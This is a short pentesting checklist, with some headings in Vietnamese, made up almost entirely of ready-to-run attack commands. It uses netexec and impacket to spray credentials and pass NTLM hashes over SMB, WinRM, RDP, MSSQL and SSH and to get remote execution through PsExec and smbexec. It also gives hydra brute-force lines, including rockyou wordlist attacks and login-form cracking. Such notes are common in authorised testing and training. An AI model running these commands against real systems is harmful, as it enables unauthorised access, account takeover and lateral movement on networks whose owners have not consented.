ưu tiên dò smb, winrm, rdp
PsExec = SMB (TCP 445) + xác thực + quyền quản trị + Windows Service
- [ ] `nxc smb targets.txt -d <domain> -u 'user' -p 'password' --shares`
- [ ] `nxc rdp targets.txt -d <domain> -u 'user' -p 'password'`
- [ ] `netexec winrm <Target-IP> -u carl.dean -p /usr/share/wordlists/rockyou.txt --ignore-pw-decoding`
- [ ] `nxc mssql <target-ip> -d <domain> -u <username> -p <password>`
- [ ] `nxc winrm <target-ip> -d <domain> -u <username> -p <password>`
- [ ] `nxc ssh 10.0.2.4 -u users.txt -p password.txt`
- [ ] `impacket-psexec <domain>/<user>:<pass>@<target-ip>` 
- [ ] `impacket-smbexec -k -no-pass '<domain>'/'<username>'@'<target_hostname>'`
- local-auth
	- [ ] `nxc winrm <target-ip> -u users.txt -p pass.txt --local-auth`
	- [ ] `nxc mssql <target-ip> -u users.txt -p pass.txt --local-auth`
	- [ ] `nxc rdp <target-ip> -u users.txt -p pass.txt --local-auth`
	- [ ] `nxc smb 192.168.x.0/24 -u Administrator -H '<NTLM hash>' --local-auth`
	- [ ] `impacket-psexec -hashes :<NTLM hash> <user>@<target-ip> -local-auth` 

- Hash
	- [ ] `nxc winrm <target-ip> -u <username> -H <NTLM-HASH> -d <domain>`
	- [ ] `nxc rdp <target-ip> -u <username> -H <NTLM-HASH> -d <domain>`
	- [ ] `nxc smb <target-ip> -u <username> -H <NTLM-HASH>`
	- [ ] `nxc mssql <target-ip> -u <username> -H <NTLM-HASH>`
	- [ ] `impacket-psexec -hashes :<NTLM-hash> <user>@<target-ip>`


`ssh`, `ftp`, `rdp`, `smb`, `mysql`, `mssql`, `postgres`, `vnc`, `smtp`, `pop3`, `imap`, `http-get`, `http-post-form`.
- [ ] `hydra -l <username> -p '<known_password>' <target> <service>`
- [ ] `hydra -l elly -e nsr ftp://<Target-IP> -V`

```
hydra -l userlist.txt -P passlist.txt <Target-IP> \
      http-post-form "/login:username=^USER^&password=^PASS^\:F=Invalid login"
```

```
hydra -L users.txt -P passwords.txt <Target-IP> \
  http-post-form "/admin/login.php:username=^USER^&password=^PASS^\:F=Invalid credentials" \
  -t 3 -f -o results.txt
```